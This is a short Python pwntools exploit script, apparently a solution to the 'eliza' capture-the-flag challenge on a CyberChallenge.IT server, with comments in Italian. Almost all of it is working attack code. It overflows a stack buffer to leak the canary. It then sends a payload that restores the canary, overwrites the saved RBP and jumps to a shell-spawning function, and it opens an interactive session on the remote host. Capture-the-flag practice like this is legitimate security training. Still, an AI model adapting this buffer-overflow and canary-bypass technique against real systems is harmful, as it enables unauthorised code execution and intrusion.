#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template eliza
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'eliza')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Partial RELRO
# Stack:      Canary found
# NX:         NX enabled
# PIE:        No PIE (0x400000)
# Stripped:   No

spawn_shell = exe.sym['sp4wn_4_sh311']

io = remote("eliza.challs.cyberchallenge.it", 9131)
payload = b"A"*73
io.sendafter(b'Ask me anything...\n',payload)

io.recvuntil(b'Sorry, "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA')
             

canary = io.recvuntil(b'" is',drop=True)


print(canary)


payload = flat(
    b'A'*72,    # Riempio il buffer
    b'\x00', # L'inizio del canarino (il suo terminatore che devo riaggiungere)
    canary[:7],
    b'B'*8,  # Registro RBP che devo riempire
    spawn_shell
)

io.sendline(payload) # Devo prima mandare il payload e poi mandare il \n perchè quando arrivo al break vado direttamente al return e devo prima popolarlo quindi
io.send(b"\n") # Se guardo l'eseguibile con ida vedo che per arrivare al return devo uscire dal while(1) e ci sta un break solo se il primo carattere è un \n

io.interactive()

